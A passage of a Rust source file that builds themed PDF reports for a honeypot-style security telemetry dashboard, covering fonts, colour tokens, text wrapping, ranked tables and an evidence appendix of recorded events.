//! PDF report composer, in the look of the dashboard ("Verbatim",
//! #5108 / #5134).
//!
//! Two voices, as on the screen. What APIARY says stands on paper, in the
//! sans face. What a visitor or a machine sent stands on tape (a dark band),
//! in the mono face, whole: a recorded line wraps at the edge like a
//! terminal, keeps its spaces and line ends, and never carries a word of
//! ours. Flat and ruled, no boxes and no zebra: an ink rule over a section,
//! hairlines between rows. Red only for critical and high, and always with
//! the word. The light report stands on white, for the printer.
//!
//! - Colours: `assets_pdf/verbatim-tokens.json`, a copy of the dashboard's
//!   `public/brand/verbatim/tokens.json`, which is generated from its
//!   `roles.ts`. Nothing in this file names a colour of its own.
//! - Faces: Schibsted Grotesk (regular, semibold) and Atkinson Hyperlegible
//!   Mono, the dashboard's two, as static instances without layout tables
//!   (`assets_pdf/fonts/`, SIL OFL 1.1, licences beside them). They are
//!   embedded whole: `printpdf` is built without its `text_layout` feature
//!   (which pulls azul-layout), so it does not subset. That is about 95 kB a
//!   report before compression.
//!   The faces cover Latin. A character they do not have, and every control
//!   character, is written as its code point (`\u{1b}`), never dropped.
//! - The mark in the page head is drawn as two shapes, not as a picture.
//!
//! Built on `printpdf`, which handles object numbering, xref/trailer and
//! content-stream encoding (#1612).
//!
//! This module is pure: given an already-assembled [`ReportData`] plus a
//! theme/branding/element selection, it returns PDF bytes. It does not
//! touch Elasticsearch or HTTP — gathering `ReportData` from live telemetry
//! is reports_data.rs's job (phase 4b).

use std::sync::OnceLock;

use printpdf::{
    Color, FontId, LinePoint, Mm, Op, PaintMode, ParsedFont, PdfDocument as PrintPdfDocument, PdfFontHandle,
    PdfPage as PrintPdfPage, PdfSaveOptions, Point as PrintPoint, Polygon, PolygonRing, Pt, Rect as PrintRect,
    Rgb as PrintRgb, TextItem, WindingOrder,
};
use serde_json::Value;

const PDF_PAGE_WIDTH: f64 = 595.0;
const PDF_PAGE_HEIGHT: f64 = 842.0;
/// The margin left and right, and the width between them.
const MARGIN: f64 = 40.0;
const CONTENT: f64 = PDF_PAGE_WIDTH - 2.0 * MARGIN;
/// Nothing is drawn below this line but the footer.
const PAGE_FLOOR: f64 = 55.0;
/// The question the product answers; it stands on the cover.
const TAGLINE: &str = "How far did they get?";

/// Bounds how much of a single event's alert/detail/command/path field
/// `event_appendix` renders — mirrors eventAppendixDetailCap (#885).
const EVENT_APPENDIX_DETAIL_CAP: usize = 2000;

/// Cuts `s` to at most `max` bytes without splitting a multi-byte UTF-8
/// character in half.
fn truncate_utf8(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut end = max;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

#[derive(Clone, Copy, Debug, PartialEq)]
pub struct PdfRgb {
    pub r: f64,
    pub g: f64,
    pub b: f64,
}

impl PdfRgb {
    fn to_color(self) -> Color {
        Color::Rgb(PrintRgb { r: self.r as f32, g: self.g as f32, b: self.b as f32, icc_profile: None })
    }

    /// `#rrggbb`, as the token file writes a colour.
    fn hex(value: &str) -> Option<PdfRgb> {
        let digits = value.strip_prefix('#').filter(|d| d.len() == 6)?;
        let part = |at: usize| u8::from_str_radix(digits.get(at..at + 2)?, 16).ok().map(|v| f64::from(v) / 255.0);
        Some(PdfRgb { r: part(0)?, g: part(2)?, b: part(4)? })
    }
}

/// The roles of the look a report draws with, in one mode. The names are the
/// token file's.
#[derive(Clone, Copy, Debug, PartialEq)]
pub struct PdfTheme {
    /// On a dark page the tape is a well below the paper and needs its edge.
    pub dark: bool,
    /// The page: white in the light report (it is made for the printer),
    /// the paper in the dark one.
    pub page: PdfRgb,
    pub paper_sunk: PdfRgb,
    pub ink: PdfRgb,
    pub ink_soft: PdfRgb,
    pub rule: PdfRgb,
    pub field_rule: PdfRgb,
    pub tape: PdfRgb,
    pub tape_rule: PdfRgb,
    pub tape_ink: PdfRgb,
    pub mark: PdfRgb,
    pub on_mark: PdfRgb,
    pub alarm: PdfRgb,
    pub on_alarm: PdfRgb,
    pub alarm_soft: PdfRgb,
}

/// The dashboard's roles, copied from its `public/brand/verbatim/tokens.json`
/// (each role: its light and its dark value).
static TOKENS: &str = include_str!("../assets_pdf/verbatim-tokens.json");

fn theme_from_tokens(tokens: &Value, dark: bool) -> Option<PdfTheme> {
    let role = |name: &str| PdfRgb::hex(tokens["roles"][name][usize::from(dark)].as_str()?);
    Some(PdfTheme {
        dark,
        page: role(if dark { "paper" } else { "paperOver" })?,
        paper_sunk: role("paperSunk")?,
        ink: role("ink")?,
        ink_soft: role("inkSoft")?,
        rule: role("rule")?,
        field_rule: role("fieldRule")?,
        tape: role("tape")?,
        tape_rule: role("tapeRule")?,
        tape_ink: role("tapeInk")?,
        mark: role("mark")?,
        on_mark: role("onMark")?,
        alarm: role("alarm")?,
        on_alarm: role("onAlarm")?,
        alarm_soft: role("alarmSoft")?,
    })
}

fn themes() -> &'static [PdfTheme; 2] {
    static THEMES: OnceLock<[PdfTheme; 2]> = OnceLock::new();
    THEMES.get_or_init(|| {
        let tokens: Value = serde_json::from_str(TOKENS).unwrap_or(Value::Null);
        [false, true].map(|dark| {
            theme_from_tokens(&tokens, dark).expect("the embedded token file names every role a report draws with")
        })
    })
}

/// The light report: ink on white, for the printer and for grey print.
pub fn pdf_theme_light() -> PdfTheme {
    themes()[0]
}

/// The dark report, for the screen.
pub fn pdf_theme_dark() -> PdfTheme {
    themes()[1]
}

pub fn pdf_theme_named(name: &str) -> PdfTheme {
    if name == "light" {
        pdf_theme_light()
    } else {
        pdf_theme_dark()
    }
}

/// How a level is shown (the Earned Red Rule): critical is filled with the
/// alarm colour, high is tinted with it, and everything below is ink on sunk
/// paper. The word always stands in it; hue is not the carrier.
#[derive(Clone, Copy, PartialEq, Debug)]
enum Weight {
    Critical,
    High,
    Plain,
}

fn level_weight(level: &str) -> Weight {
    match level.to_lowercase().as_str() {
        "critical" => Weight::Critical,
        "high" | "severe" => Weight::High,
        _ => Weight::Plain,
    }
}

/// The operator-configurable identity of a report: header/footer copy,
/// classification line, and author. Empty fields fall back to the
/// deployment defaults so existing output stays byte-identical.
#[derive(Clone, Debug, Default)]
pub struct PdfBranding {
    pub header_left: String,
    pub header_right: String,
    pub footer_left: String,
    pub classification: String,
    pub author: String,
}

pub fn default_pdf_branding() -> PdfBranding {
    PdfBranding {
        header_left: "APIARY".into(),
        header_right: "DEFENSIVE SECURITY OPERATIONS".into(),
        footer_left: "PRIVATE - APIARY".into(),
        classification: "PRIVATE - contains hostile-source telemetry and forensic indicators".into(),
        author: String::new(),
    }
}

impl PdfBranding {
    pub fn with_defaults(mut self) -> Self {
        let defaults = default_pdf_branding();
        if self.header_left.is_empty() {
            self.header_left = defaults.header_left;
        }
        if self.header_right.is_empty() {
            self.header_right = defaults.header_right;
        }
        if self.footer_left.is_empty() {
            self.footer_left = defaults.footer_left;
        }
        if self.classification.is_empty() {
            self.classification = defaults.classification;
        }
        self
    }
}

/// Element ID strings a report definition selects, in Reports studio order.
/// These exact string literals are also the wire values the definitions API
/// stores/accepts — keep them in sync with dashboard/reports_store.go's
/// elementCover/etc. constants.
pub const ELEMENT_COVER: &str = "cover";
pub const ELEMENT_METRICS: &str = "metrics";
pub const ELEMENT_ASSESSMENT: &str = "assessment";
pub const ELEMENT_FINDINGS: &str = "findings";
pub const ELEMENT_RECOMMENDATIONS: &str = "recommendations";
pub const ELEMENT_TOP_SENSORS: &str = "top_sensors";
pub const ELEMENT_TOP_SOURCES: &str = "top_sources";
pub const ELEMENT_TOP_SIGNATURES: &str = "top_signatures";
pub const ELEMENT_TOP_ASNS: &str = "top_asns";
pub const ELEMENT_TOP_COUNTRIES: &str = "top_countries";
pub const ELEMENT_TOP_PORTS: &str = "top_ports";
pub const ELEMENT_OPERATIONAL_ALERTS: &str = "operational_alerts";
pub const ELEMENT_EVENT_APPENDIX: &str = "event_appendix";
pub const ELEMENT_PARAMETERS: &str = "parameters";

/// One ranked key/count row (mirrors dashboard/pages_data.go's `kv`).
#[derive(Clone, Debug, Default)]
pub struct Kv {
    pub key: String,
    pub count: i64,
    #[allow(dead_code)] // ported for parity; no report element reads it yet
    pub link: String,
    /// Full value when `key` is shortened for display; falls back to `key`.
    pub title: String,
}

/// One operational dashboard alert record (dashboard-alert-state-v1 shape —
/// see src/worker.rs's Notifier::observe for the field names already in use
/// in this crate: Key/Message/Link/FirstSeen/LastSeen/Count/Acknowledged).
/// Only the fields `operational_alerts()` actually renders are kept here.
#[derive(Clone, Debug, Default)]
pub struct AlertRecord {
    pub message: String,
    pub count: i64,
    pub acknowledged: bool,
}

/// One representative event row for the evidence appendix. A local,
/// report-specific shape rather than this crate's ECS-oriented EventRow
/// (src/events.rs) — the appendix wants alert/detail/command/path as
/// distinct fallback fields, which EventRow doesn't carry.
#[derive(Clone, Debug, Default)]
pub struct ReportEventRow {
    pub time: String,
    pub sensor: String,
    pub src_ip: String,
    pub port: String,
    pub alert: String,
    pub detail: String,
    pub command: String,
    pub path: String,
}

#[derive(Clone, Debug, Default)]
pub struct ReportSummary {
    pub events: i64,
    pub alerts: i64,
    pub high_severity: i64,
    pub unique_sources: i64,
    pub logins: i64,
    pub claimed_names: i64,
    pub payloads: i64,
    pub sessions: i64,
    pub commands: i64,
    pub sensors: i64,
    pub open_operational: i64,
    pub first_seen: String,
    pub last_seen: String,
    pub risk_score: i64,
    pub risk_level: String,
}

#[derive(Clone, Debug, Default)]
pub struct ReportData {
    pub generated: chrono::DateTime<chrono::Utc>,
    pub title: String,
    pub scope: String,
    pub filters: Vec<String>,
    pub summary: ReportSummary,
    pub events: Vec<ReportEventRow>,
    pub top_sensors: Vec<Kv>,
    pub top_sources: Vec<Kv>,
    pub top_signatures: Vec<Kv>,
    pub top_asns: Vec<Kv>,
    pub top_countries: Vec<Kv>,
    pub top_ports: Vec<Kv>,
    pub operational_alerts: Vec<AlertRecord>,
    pub findings: Vec<String>,
    pub recommendations: Vec<String>,
}

// -- the two typefaces --

/// Our voice (regular, semibold) and theirs (mono).
#[derive(Clone, Copy, PartialEq, Debug)]
enum Face {
    Sans,
    Bold,
    Mono,
}

static FACE_FILES: [&[u8]; 3] = [
    include_bytes!("../assets_pdf/fonts/SchibstedGrotesk-Regular.ttf"),
    include_bytes!("../assets_pdf/fonts/SchibstedGrotesk-SemiBold.ttf"),
    include_bytes!("../assets_pdf/fonts/AtkinsonHyperlegibleMono-Regular.ttf"),
];

fn faces() -> &'static [ParsedFont; 3] {
    static FACES: OnceLock<[ParsedFont; 3]> = OnceLock::new();
    FACES.get_or_init(|| {
        FACE_FILES.map(|bytes| {
            ParsedFont::from_bytes(bytes, 0, &mut Vec::new()).expect("the embedded typefaces parse (held by the tests)")
        })
    })
}

/// Headings are set a little tighter, as in the dashboard.
const HEADING_TRACKING: f64 = -0.02;
/// The size and the line of recorded text.
const TAPE_SIZE: f64 = 7.8;
const TAPE_LINE: f64 = 10.6;
/// The room between the edge of the tape and its text.
const TAPE_PAD_X: f64 = 8.0;
const TAPE_PAD_Y: f64 = 4.5;

/// The advance of one character in em. A character the face does not have
/// is drawn as its missing-glyph box and takes that box's width.
fn advance(face: Face, c: char) -> f64 {
    let font = &faces()[face as usize];
    let glyph = font.lookup_glyph_index(c as u32).unwrap_or(0);
    f64::from(font.get_glyph_width(glyph).unwrap_or(0)) / f64::from(font.units_per_em.max(1))
}

/// The text as the face can show it. The faces cover Latin, and recorded
/// bytes are not bound to it: a character the face has no glyph for, and
/// every control character, is written as its code point (`\u{1b}`,
/// `\u{436}`), so nothing leaves the page without a sign.
fn printable(face: Face, value: &str) -> std::borrow::Cow<'_, str> {
    let font = &faces()[face as usize];
    let shown = |c: char| !c.is_control() && font.lookup_glyph_index(c as u32).is_some();
    if value.chars().all(shown) {
        return std::borrow::Cow::Borrowed(value);
    }
    let mut out = String::with_capacity(value.len() + 8);
    for c in value.chars() {
        if shown(c) {
            out.push(c);
        } else {
            out.push_str(&format!("\\u{{{:x}}}", c as u32));
        }
    }
    std::borrow::Cow::Owned(out)
}

fn text_width(face: Face, size: f64, tracking: f64, value: &str) -> f64 {
    value.chars().map(|c| advance(face, c) + tracking).sum::<f64>() * size
}

/// Our own words, wrapped at `width` points between words. Runs of white
/// space become one space. A word wider than the line is broken where the
/// line ends, so nothing runs off the page.
fn wrap_text(face: Face, size: f64, width: f64, value: &str) -> Vec<String> {
    let mut lines = Vec::new();
    let mut line = String::new();
    let mut used = 0.0;
    let space = advance(face, ' ') * size;
    for word in value.split_whitespace() {
        let word = printable(face, word);
        let word = word.as_ref();
        let word_width = text_width(face, size, 0.0, word);
        if !line.is_empty() && used + space + word_width <= width {
            line.push(' ');
            line.push_str(word);
            used += space + word_width;
            continue;
        }
        if !line.is_empty() {
            lines.push(std::mem::take(&mut line));
        }
        used = 0.0;
        for c in word.chars() {
            let step = advance(face, c) * size;
            if !line.is_empty() && used + step > width {
                lines.push(std::mem::take(&mut line));
                used = 0.0;
            }
            line.push(c);
            used += step;
        }
    }
    if !line.is_empty() || lines.is_empty() {
        lines.push(line);
    }
    lines
}

/// A recorded text as the lines of a tape `width` points wide: its own line
/// ends are kept, its spaces are kept, and a line longer than the tape goes
/// on in the next row at the character where the row ends, as in a terminal.
/// A tab becomes four spaces. Nothing is dropped.
fn wrap_recorded(width: f64, value: &str) -> Vec<String> {
    let columns = ((width / (advance(Face::Mono, 'M') * TAPE_SIZE)).floor() as usize).max(1);
    let mut rows = Vec::new();
    for line in value.split('\n') {
        let line = line.strip_suffix('\r').unwrap_or(line).replace('\t', "    ");
        let chars: Vec<char> = printable(Face::Mono, &line).chars().collect();
        if chars.is_empty() {
            rows.push(String::new());
            continue;
        }
        rows.extend(chars.chunks(columns).map(|row| row.iter().collect::<String>()));
    }
    rows
}

/// The height `section` takes, for callers that keep a heading with its
/// first row.
const SECTION_HEIGHT: f64 = 41.0;

/// One figure of a row of figures.
struct Figure<'a> {
    label: &'a str,
    value: String,
    /// A level, shown as a label beside the value.
    level: Option<String>,
}

/// Which slice of a tape is drawn: its upper edge, a row, its lower edge.
#[derive(Clone, Copy, PartialEq)]
enum TapePart {
    Top,
    Row,
    Bottom,
}

struct PdfReportWriter {
    doc: PrintPdfDocument,
    /// The embedded faces, in the order of [`Face`].
    fonts: [FontId; 3],
    theme: PdfTheme,
    branding: PdfBranding,
    footer_left: String,
    pages: Vec<Vec<Op>>,
    ops: Vec<Op>,
    page_started: bool,
    y: f64,
    /// Layout probe (#3524): ops on the page when the current element began,
    /// and whether its first page break left that page untouched.
    watch_ops: usize,
    watch_start: (usize, f64),
    break_untouched: Option<bool>,
}

impl PdfReportWriter {
    fn new(theme: PdfTheme, branding: PdfBranding) -> Self {
        let mut doc = PrintPdfDocument::new("APIARY Report");
        let fonts = [Face::Sans, Face::Bold, Face::Mono].map(|face| doc.add_font(&faces()[face as usize]));
        let footer_left = branding.footer_left.clone();
        PdfReportWriter {
            doc,
            fonts,
            theme,
            branding,
            footer_left,
            pages: Vec::new(),
            ops: Vec::new(),
            page_started: false,
            y: 0.0,
            watch_ops: 0,
            watch_start: (0, 0.0),
            break_untouched: None,
        }
    }

    fn begin_element(&mut self) {
        self.watch_ops = self.ops.len();
        self.watch_start = (self.page_count(), self.y);
        self.break_untouched = None;
    }

    fn push(&mut self, op: Op) {
        self.ops.push(op);
    }

    fn new_page(&mut self) {
        if self.break_untouched.is_none() {
            self.break_untouched = Some(self.ops.len() == self.watch_ops);
        }
        if self.page_started {
            self.pages.push(std::mem::take(&mut self.ops));
        }
        self.page_started = true;
        let t = self.theme;
        self.rect(0.0, 0.0, PDF_PAGE_WIDTH, PDF_PAGE_HEIGHT, t.page);
        // The page head: the mark, who the report is from, and an ink rule.
        let baseline = PDF_PAGE_HEIGHT - 36.0;
        self.mark(MARGIN, baseline - 3.4, 14.0);
        let header_left = self.branding.header_left.clone();
        let header_right = self.branding.header_right.clone();
        self.text(MARGIN + 21.0, baseline, 10.5, Face::Bold, t.ink, &header_left);
        self.text_right(PDF_PAGE_WIDTH - MARGIN, baseline, 7.5, Face::Sans, t.ink_soft, &header_right);
        self.rule(MARGIN, PDF_PAGE_HEIGHT - 48.0, CONTENT, 0.8, t.ink);
        self.y = PDF_PAGE_HEIGHT - 74.0;
    }

    fn ensure(&mut self, height: f64) {
        if self.y - height < PAGE_FLOOR {
            self.new_page();
        }
    }

    /// The head of the report: the question, the title as the answer's
    /// name, and what the report covers.
    fn cover(&mut self, data: &ReportData) {
        let t = self.theme;
        self.text(MARGIN, self.y, 11.0, Face::Sans, t.ink_soft, TAGLINE);
        self.y -= 30.0;
        // A title is never cut: it wraps over as many lines as it needs.
        for line in wrap_text(Face::Bold, 24.0, CONTENT, &data.title) {
            self.heading(MARGIN, self.y, 24.0, t.ink, &line);
            self.y -= 28.0;
        }
        self.y -= 4.0;
        // #1567: "not available to not available" read as a copy bug --
        // when neither bound is known, say so once.
        let window = if !data.summary.first_seen.is_empty() || !data.summary.last_seen.is_empty() {
            format!(
                "{} to {}",
                first_non_empty(&[&data.summary.first_seen], "unknown"),
                first_non_empty(&[&data.summary.last_seen], "unknown"),
            )
        } else {
            "not available".to_string()
        };
        let facts = [
            ("Scope", data.scope.clone(), Face::Sans),
            ("Author", self.branding.author.clone(), Face::Sans),
            ("Generated", data.generated.format("%Y-%m-%d %H:%M:%S UTC").to_string(), Face::Sans),
            ("Observed window", window, Face::Sans),
            ("Classification", self.branding.classification.clone(), Face::Bold),
        ];
        for (label, value, face) in facts.iter().filter(|(_, value, _)| !value.is_empty()) {
            self.text(MARGIN, self.y, 8.0, Face::Sans, t.ink_soft, label);
            for line in wrap_text(*face, 8.8, CONTENT - 96.0, value) {
                self.text(MARGIN + 96.0, self.y, 8.8, *face, t.ink, &line);
                self.y -= 12.5;
            }
        }
        self.y -= 16.0;
    }

    /// An ink rule over the section and its title under it.
    fn section(&mut self, title: &str) {
        let t = self.theme;
        // Keep a section heading with at least one useful row or paragraph
        // beneath it.
        self.ensure(70.0);
        self.y -= 6.0;
        self.rule(MARGIN, self.y, CONTENT, 0.8, t.ink);
        self.y -= 17.0;
        self.heading(MARGIN, self.y, 13.0, t.ink, title);
        self.y -= 18.0;
    }

    fn paragraph(&mut self, value: &str) {
        let t = self.theme;
        let lines = wrap_text(Face::Sans, 9.0, CONTENT, value);
        // The first lines stay together; a long text then runs on over the
        // pages it needs.
        self.ensure(lines.len().min(3) as f64 * 13.0 + 6.0);
        for line in &lines {
            self.ensure(13.0);
            self.text(MARGIN, self.y, 9.0, Face::Sans, t.ink, line);
            self.y -= 13.0;
        }
        self.y -= 6.0;
    }

    fn metric_grid(&mut self, summary: &ReportSummary) {
        let plain = |label, value: i64| Figure { label, value: value.to_string(), level: None };
        self.figures(&[
            plain("Matching events", summary.events),
            plain("Unique sources", summary.unique_sources),
            plain("Alert records", summary.alerts),
            plain("High severity", summary.high_severity),
            plain("Login attempts", summary.logins),
            plain("Payload observations", summary.payloads),
            plain("Sessions", summary.sessions),
            Figure {
                label: "Risk rating",
                value: summary.risk_score.to_string(),
                level: Some(summary.risk_level.to_uppercase()).filter(|level| !level.is_empty()),
            },
        ]);
    }

    /// Figures four to a row, set off from each other by a hairline, not by
    /// boxes. A value that does not fit is set smaller, then over up to three
    /// lines.
    fn figures(&mut self, cells: &[Figure]) {
        let t = self.theme;
        let (cell_w, cell_h) = (CONTENT / 4.0, 46.0);
        for (index, cell) in cells.iter().enumerate() {
            let column = index % 4;
            if column == 0 {
                self.ensure(cell_h + 10.0);
            }
            let left = MARGIN + column as f64 * cell_w;
            let top = self.y;
            let (x, room) = if column == 0 { (left, cell_w - 10.0) } else { (left + 10.0, cell_w - 20.0) };
            if column > 0 {
                self.rule(left, top - cell_h, 0.5, cell_h, t.rule);
            }
            self.text(x, top - 8.0, 7.8, Face::Sans, t.ink_soft, cell.label);
            let value = if cell.value.is_empty() { "not available" } else { cell.value.as_str() };
            let label_room = cell.level.as_deref().map_or(0.0, |level| label_width(level) + 6.0);
            let large = text_width(Face::Bold, 16.0, HEADING_TRACKING, value);
            if large + label_room <= room {
                self.heading(x, top - 31.0, 16.0, t.ink, value);
                if let Some(level) = cell.level.as_deref() {
                    self.label(x + large + 6.0, top - 31.0, level);
                }
            } else if text_width(Face::Bold, 11.0, 0.0, value) + label_room <= room {
                self.text(x, top - 29.0, 11.0, Face::Bold, t.ink, value);
                if let Some(level) = cell.level.as_deref() {
                    self.label(x + text_width(Face::Bold, 11.0, 0.0, value) + 6.0, top - 29.0, level);
                }
            } else {
                // The level keeps its line: the value has one line less.
                let rows = if cell.level.is_some() { 2 } else { 3 };
                for (row, line) in wrap_text(Face::Bold, 8.2, room, value).iter().take(rows).enumerate() {
                    self.text(x, top - 21.0 - row as f64 * 10.0, 8.2, Face::Bold, t.ink, line);
                }
                if let Some(level) = cell.level.as_deref() {
                    self.label(x, top - 42.0, level);
                }
            }
            if column == 3 || index == cells.len() - 1 {
                self.y -= cell_h + 10.0;
            }
        }
        self.y -= 4.0;
    }

    /// A titled list of our own statements.
    fn bullets(&mut self, title: &str, items: &[String]) {
        let t = self.theme;
        if items.is_empty() {
            return;
        }
        self.ensure(34.0);
        self.text(MARGIN, self.y, 10.0, Face::Bold, t.ink, title);
        self.y -= 16.0;
        for item in items {
            let lines = wrap_text(Face::Sans, 8.8, CONTENT - 12.0, item);
            self.ensure(lines.len().min(3) as f64 * 12.0 + 3.0);
            self.rect(MARGIN + 1.0, self.y + 2.0, 2.4, 2.4, t.ink_soft);
            for line in &lines {
                self.ensure(12.0);
                self.text(MARGIN + 12.0, self.y, 8.8, Face::Sans, t.ink, line);
                self.y -= 12.0;
            }
            self.y -= 2.0;
        }
        self.y -= 6.0;
    }

    /// A titled list of recorded values (names a sample asked for, files it
    /// changed, strings found in it): one tape, one value to a row, each
    /// whole. A list longer than `limit` says on paper how many are left out.
    fn recorded(&mut self, title: &str, values: &[String], limit: usize) {
        let t = self.theme;
        if values.is_empty() {
            return;
        }
        self.ensure(16.0 + 2.0 * TAPE_PAD_Y + TAPE_LINE + 8.0);
        self.text(MARGIN, self.y, 10.0, Face::Bold, t.ink, title);
        self.y -= 8.0;
        let shown = &values[..values.len().min(limit)];
        let rows: Vec<String> =
            shown.iter().flat_map(|value| wrap_recorded(CONTENT - 2.0 * TAPE_PAD_X, value)).collect();
        self.tape(MARGIN, CONTENT, &rows);
        if values.len() > limit {
            self.ensure(14.0);
            self.y -= 12.0;
            let note = format!("{} additional entries omitted from this bounded report", values.len() - limit);
            self.text(MARGIN, self.y, 8.0, Face::Sans, t.ink_soft, &note);
        }
        self.y -= 16.0;
    }

    /// A tape from `self.y` down: the rows in the mono face on the dark
    /// ground. It goes on over a page break. The caller makes sure the first
    /// rows have room.
    fn tape(&mut self, x: f64, width: f64, rows: &[String]) {
        let t = self.theme;
        self.tape_part(x, width, TAPE_PAD_Y, TapePart::Top);
        for row in rows {
            if self.y - TAPE_LINE - TAPE_PAD_Y < PAGE_FLOOR {
                self.tape_part(x, width, TAPE_PAD_Y, TapePart::Bottom);
                self.new_page();
                self.tape_part(x, width, TAPE_PAD_Y, TapePart::Top);
            }
            self.tape_part(x, width, TAPE_LINE, TapePart::Row);
            self.text(x + TAPE_PAD_X, self.y + 3.0, TAPE_SIZE, Face::Mono, t.tape_ink, row);
        }
        self.tape_part(x, width, TAPE_PAD_Y, TapePart::Bottom);
    }

    fn tape_part(&mut self, x: f64, width: f64, height: f64, part: TapePart) {
        let t = self.theme;
        self.y -= height;
        // A hair into the slice above, so that no seam shows between slices.
        let overlap = if part == TapePart::Top { 0.0 } else { 0.3 };
        self.rect(x, self.y, width, height + overlap, t.tape);
        if t.dark {
            self.rule(x, self.y, 0.5, height + overlap, t.tape_rule);
            self.rule(x + width - 0.5, self.y, 0.5, height + overlap, t.tape_rule);
            match part {
                TapePart::Top => self.rule(x, self.y + height - 0.5, width, 0.5, t.tape_rule),
                TapePart::Bottom => self.rule(x, self.y, width, 0.5, t.tape_rule),
                TapePart::Row => {}
            }
        }
    }

    /// A ranked table. `mono` for keys that are recorded values (an address,
    /// a port): they keep the face in which 0 and O are told apart.
    fn top_table(&mut self, title: &str, label: &str, rows: &[Kv], mono: bool) {
        let t = self.theme;
        if rows.is_empty() {
            return;
        }
        let (face, size) = if mono { (Face::Mono, 8.0) } else { (Face::Sans, 8.6) };
        let key_width = CONTENT - 200.0;
        let lines_of = |row: &Kv| wrap_text(face, size, key_width, first_non_empty(&[&row.title, &row.key], ""));
        let height_of = |lines: usize| (lines as f64 * 11.0 + 9.0).max(20.0);
        self.ensure(SECTION_HEIGHT + 20.0 + height_of(lines_of(&rows[0]).len()));
        self.section(title);
        let max_count = rows[0].count.max(1);
        let columns = [(label, MARGIN, false), ("Events", PDF_PAGE_WIDTH - MARGIN, true)];
        self.table_header(&columns);
        for row in rows {
            let lines = lines_of(row);
            let height = height_of(lines.len());
            self.table_row_room(height, &columns);
            let top = self.y;
            for (index, line) in lines.iter().enumerate() {
                self.text(MARGIN, top - 13.0 - index as f64 * 11.0, size, face, t.ink, line);
            }
            let bar_width = (115.0 * row.count as f64 / max_count as f64).clamp(0.0, 115.0);
            self.rect(PDF_PAGE_WIDTH - MARGIN - 170.0, top - 12.6, bar_width, 3.0, t.ink);
            self.text_right(PDF_PAGE_WIDTH - MARGIN, top - 13.0, 8.2, Face::Mono, t.ink, &row.count.to_string());
            self.y -= height;
            self.rule(MARGIN, self.y, CONTENT, 0.5, t.rule);
        }
        self.y -= 10.0;
    }

    /// The column heads of a table: each a text, where it stands, and
    /// whether it ends there instead of starting there.
    fn table_header(&mut self, columns: &[(&str, f64, bool)]) {
        let t = self.theme;
        self.ensure(20.0);
        for (text, x, ends_here) in columns {
            if *ends_here {
                self.text_right(*x, self.y - 11.0, 7.8, Face::Sans, t.ink_soft, text);
            } else {
                self.text(*x, self.y - 11.0, 7.8, Face::Sans, t.ink_soft, text);
            }
        }
        self.y -= 17.0;
        self.rule(MARGIN, self.y, CONTENT, 0.6, t.field_rule);
    }

    /// Room for the next row of a table. A row that goes to a new page
    /// stands under the column heads again: a page of a printed report is
    /// read on its own.
    fn table_row_room(&mut self, height: f64, columns: &[(&str, f64, bool)]) {
        if self.y - height < PAGE_FLOOR {
            self.new_page();
            self.table_header(columns);
        }
    }

    fn operational_alerts(&mut self, alerts: &[AlertRecord]) {
        let t = self.theme;
        if alerts.is_empty() {
            return;
        }
        let message_x = MARGIN + 96.0;
        let lines_of = |alert: &AlertRecord| wrap_text(Face::Sans, 8.4, CONTENT - 96.0 - 60.0, &alert.message);
        let height_of = |lines: usize| (lines as f64 * 11.0 + 9.0).max(20.0);
        self.ensure(SECTION_HEIGHT + 20.0 + height_of(lines_of(&alerts[0]).len()));
        self.section("Operational dashboard alerts");
        let columns = [("State", MARGIN, false), ("Message", message_x, false), ("Count", PDF_PAGE_WIDTH - MARGIN, true)];
        self.table_header(&columns);
        for alert in alerts.iter().take(40) {
            let lines = lines_of(alert);
            let height = height_of(lines.len());
            self.table_row_room(height, &columns);
            let top = self.y;
            let (state, ink) = if alert.acknowledged { ("ACKNOWLEDGED", t.ink_soft) } else { ("OPEN", t.ink) };
            self.text(MARGIN, top - 13.0, 7.4, Face::Bold, ink, state);
            for (index, line) in lines.iter().enumerate() {
                self.text(message_x, top - 13.0 - index as f64 * 11.0, 8.4, Face::Sans, t.ink, line);
            }
            self.text_right(PDF_PAGE_WIDTH - MARGIN, top - 13.0, 8.2, Face::Mono, t.ink, &alert.count.to_string());
            self.y -= height;
            self.rule(MARGIN, self.y, CONTENT, 0.5, t.rule);
        }
        self.y -= 10.0;
    }

    fn event_appendix(&mut self, events: &[ReportEventRow], appendix_limit: i64) {
        let t = self.theme;
        self.section("Evidence appendix - representative events");
        if events.is_empty() || appendix_limit <= 0 {
            self.paragraph("No matching event records were available.");
            return;
        }
        let limit = (appendix_limit as usize).min(events.len());
        let summary =
            format!("Showing the newest {limit} of {} matching records. Use the dashboard Event Explorer or Elasticsearch export for the complete machine-readable dataset.", events.len());
        self.paragraph(&summary);
        for event in &events[..limit] {
            // What was recorded, on tape; a record with none of these fields
            // has only our word for it.
            let recorded = first_non_empty(&[&event.alert, &event.detail, &event.command, &event.path], "");
            let cut = recorded.len() > EVENT_APPENDIX_DETAIL_CAP;
            let rows = if recorded.is_empty() {
                Vec::new()
            } else {
                wrap_recorded(CONTENT - 2.0 * TAPE_PAD_X, truncate_utf8(recorded, EVENT_APPENDIX_DETAIL_CAP))
            };
            // The head stays with the first rows of its line.
            self.ensure(15.0 + rows.len().clamp(1, 3) as f64 * TAPE_LINE + 2.0 * TAPE_PAD_Y + 10.0);
            self.event_head(event);
            if rows.is_empty() {
                self.y -= 11.0;
                self.text(MARGIN, self.y, 8.4, Face::Sans, t.ink_soft, "event");
            } else {
                self.tape(MARGIN, CONTENT, &rows);
            }
            if cut {
                self.ensure(12.0);
                self.y -= 11.0;
                let note = format!("Cut after {EVENT_APPENDIX_DETAIL_CAP} bytes for this report.");
                self.text(MARGIN, self.y, 7.8, Face::Sans, t.ink_soft, &note);
            }
            self.y -= 11.0;
        }
    }

    /// When, which sensor, from where, to which port: one line over the
    /// record.
    fn event_head(&mut self, event: &ReportEventRow) {
        let t = self.theme;
        self.y -= 9.0;
        let mut x = MARGIN;
        let parts = [
            (event.time.as_str(), Face::Mono, 7.8, t.ink_soft, ""),
            (event.sensor.as_str(), Face::Bold, 8.2, t.ink, ""),
            (event.src_ip.as_str(), Face::Mono, 7.8, t.ink, ""),
            (event.port.as_str(), Face::Mono, 7.8, t.ink, "port "),
        ];
        for (value, face, size, ink, lead) in parts {
            if value.is_empty() {
                continue;
            }
            if !lead.is_empty() {
                self.text(x, self.y, 7.6, Face::Sans, t.ink_soft, lead);
